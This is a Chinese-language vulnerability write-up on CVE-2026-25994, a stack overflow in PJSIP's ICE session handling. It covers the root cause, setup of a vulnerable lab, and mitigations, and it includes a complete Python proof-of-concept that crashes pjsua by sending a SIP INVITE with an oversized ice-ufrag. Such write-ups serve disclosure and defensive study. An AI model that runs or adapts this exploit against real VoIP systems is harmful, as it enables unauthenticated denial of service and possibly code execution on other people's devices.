> POC 仅用于学习研究，请勿用于非法用途！！！

# 漏洞简介
#### 基本信息
|项目	|内容	|
| ---------- | --------------------- |
|漏洞编号	|CVE-2026-25994	|
|漏洞名称		｜PJSIP PJNATH ICE Session 栈缓冲区溢出漏洞	｜
|公开时间		｜2026年2月11日	｜
|CVSS 4.0 评分	｜8.1（高危/High）	｜
|影响范围	｜使用PJSIP且启用ICE功能的应用程序	｜
|漏洞类型	｜栈缓冲区溢出/远程代码执行	｜
####　漏洞概述
CVE-2026-25994是PJSIP多媒体通信库中PJNATH模块存在的一个栈缓冲区溢出漏洞，当处理ICE（交互式连接建立）会话中带有超长用户名的凭证时，程序将一个长度远超目标缓冲区大小的字符串复制到128字节的栈缓冲区中，导致栈溢出。  
攻击者可以利用该漏洞，在无需认证的情况下，通过发送特制的SDP（会话描述协议）数据，造成拒绝服务或实现远程代码执行。　　

#### 受影响版本
PJSIP ≤ 2.16

#### 不同应用场景影响差异
|场景	|影响程度	|说明	|
| ---------- | --------------------- |---------- | 
|使用ICE的VoIP应用	|🔴 严重	|可直接导致应用崩溃或远程代码执行	|
|不使用ICE的应用	|🟢 不受影响	|漏洞位于ICE模块，未启用则不受影响	|
|嵌入式设备	|🔴 严重	|资源受限，溢出更易造成崩溃，且往往运行高权限	|

核心触发条件：应用程序必须启用ICE功能。ICE是PJSIP用于NAT穿透的关键组件，在VoIP、视频会议等实时通信场景中广泛使用。

#　漏洞原理分析
#### 根本原因
PJSIP在处理ICE会话时，会从收到的SDP（会话描述协议）消息中解析a=ice-ufrag属性值，该值被复制到一个128字节的栈缓冲区char buf[128]中，但复制操作未对源字符串长度进行检查。  
当攻击者提供的ice-ufrag长度超过128字节时，数据会溢出缓冲区，覆盖栈上的返回地址、栈帧指针等关键数据。  

#### 攻击流程
```text
攻击者 ──► 发送SIP INVITE（携带恶意SDP） ──► PJSIP应用
                                                │
                    ┌───────────────────────────┘
                    ▼
            pj_ice_sess_create_check_list()
                    │
                    ▼
        复制rem_ufrag到128字节栈缓冲区
                    │
        ┌───────────┴───────────┐
        │  rem_ufrag长度 ≥ 130  │
        └───────────┬───────────┘
                    ▼
              栈缓冲区溢出
                    │
        ┌───────────┴───────────┐
        ▼                       ▼
   拒绝服务               远程代码执行
```
#### 漏洞源码分析
pjnath/src/pjnath/ice_session.c中的漏洞代码：  

```c
// 漏洞代码（2.16及之前版本）
char buf[128];                    // ⚠️ 仅128字节的栈缓冲区
username.ptr = buf;
pj_strcpy(&username, rem_ufrag);  // ⚠️ 无长度检查！直接复制
pj_strcat2(&username, ":");
pj_strcat(&username, &ice->rx_ufrag);
```

# 靶场搭建
#### 环境要求
|组件	|要求|
| ---------- | --------------------- |
|操作系统	|Ubuntu 22.04 / Kali Linux|
|PJSIP版本	|2.16（从源码编译）|
|依赖库	|libssl-dev, libasound2-dev, libpulse-dev|
|网络	|开放UDP 5060端口|
#### 安装PJSIP 2.16
```bash
# 下载源码
cd ~/poc_env
wget https://github.com/pjsip/pjproject/archive/refs/tags/2.16.tar.gz
tar -xzf 2.16.tar.gz
cd pjproject-2.16

# 配置（必须启用ICE支持）
./configure --enable-shared

# 编译
make dep
make

# 编译PJSUA测试程序
cd pjsip-apps/src/pjsua
make
启动漏洞靶标
bash
# 启动pjsua，关键参数：
# --use-ice : 启用ICE（必须，否则漏洞不触发）
# --local-port : SIP信令端口
# --log-level : 便于观察崩溃日志

./pjsip-apps/bin/pjsua-x86_64-unknown-linux-gnu \
    --use-ice \
    --local-port=5060 \
    --log-level=5 \
    --no-tcp
```

预期输出：看到Ready字样，监听在5060端口。
![alt](url)

# 漏洞复现
#### 环境
|角色	|环境	|说明|
| ---------- | --------------------- | ---------- |
|攻击机	|Kali Linux	|运行PoC脚本|
|靶机	|Ubuntu + PJSIP 2.16	|运行pjsua|

#### PoC脚本
```python
#!/usr/bin/env python3
"""
CVE-2026-25994 PoC - PJSIP ICE Stack Buffer Overflow
"""

import socket
import random
import argparse
import time

DEFAULT_TARGET_IP = "192.168.101.102"
DEFAULT_TARGET_PORT = 5060

# 520字节的超长用户名，保证触发栈溢出
LONG_UFRAG = "A" * 520
LONG_PWD = "B" * 150

SDP = f"""v=0
o=- 1234567890 1234567890 IN IP4 127.0.0.1
s=Crash Test SDP
c=IN IP4 127.0.0.1
t=0 0
m=audio 40000 RTP/AVP 0 101
a=rtpmap:0 PCMU/8000
a=rtpmap:101 telephone-event/8000
a=ice-ufrag:{LONG_UFRAG}
a=ice-pwd:{LONG_PWD}
a=ice-options:trickle
a=candidate:1 1 UDP 2130706431 127.0.0.1 40000 typ host
a=sendrecv
"""

def generate_invite(target_ip: str, target_port: int) -> bytes:
    call_id = f"crash-{random.randint(100000, 999999)}@example.com"
    branch = f"z9hG4bK{random.randint(1000, 9999)}"
    tag = f"crash{random.randint(10000, 99999)}"

    invite = f"""INVITE sip:localhost@{target_ip}:{target_port} SIP/2.0
Via: SIP/2.0/UDP 127.0.0.1:15060;rport;branch={branch}
Max-Forwards: 70
From: <sip:attacker@127.0.0.1>;tag={tag}
To: <sip:localhost@{target_ip}>
Call-ID: {call_id}
CSeq: 1 INVITE
Contact: <sip:attacker@127.0.0.1:15060>
Content-Type: application/sdp
Content-Length: {len(SDP)}

{SDP}
"""
    return invite.encode("utf-8")

def crash_pjsua(target_ip: str, target_port: int, attempts: int = 3):
    print("=== PoC CVE-2026-25994 - ICE Stack Buffer Overflow ===\n")
    print(f"[+] Target → {target_ip}:{target_port}")
    print(f"[+] ufrag length = {len(LONG_UFRAG)} characters (guaranteed overflow)\n")

    for i in range(1, attempts + 1):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(4)

        try:
            invite = generate_invite(target_ip, target_port)
            print(f"[+] Attempt {i}/{attempts} - Sending INVITE...")
            sock.sendto(invite, (target_ip, target_port))

            data, _ = sock.recvfrom(4096)
            print("[+] Response received → pjsua is still alive")

        except socket.timeout:
            print("[+] TIMEOUT! pjsua has crashed (Segmentation fault)")
            print("    Check the terminal where pjsua is running.")
            sock.close()
            return

        except Exception as e:
            print(f"[-] Unexpected error: {e}")

        finally:
            sock.close()
        time.sleep(0.5)

    print("\n[-] No crash detected. Ensure --use-ice is enabled.")

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("-i", "--ip", default=DEFAULT_TARGET_IP)
    parser.add_argument("-p", "--port", type=int, default=DEFAULT_TARGET_PORT)
    parser.add_argument("-a", "--attempts", type=int, default=3)
    args = parser.parse_args()

    crash_pjsua(args.ip, args.port, args.attempts)
```
#### 复现过程截图
![alt](url)
#### 成功触发崩溃
![alt](url)


# 漏洞加固方式
#### 官方推荐
升级PJSIP至PJSIP ≥ 2.17
#### 临时加固方案
如暂时无法升级，可采取以下措施：
|措施	|说明|
| ---------- | --------------------- |
|禁用ICE	|编译时移除ICE支持，或在运行时禁用ICE功能|
|SIP防火墙规则	|仅允许可信IP地址访问SIP端口（5060 UDP/TCP）|
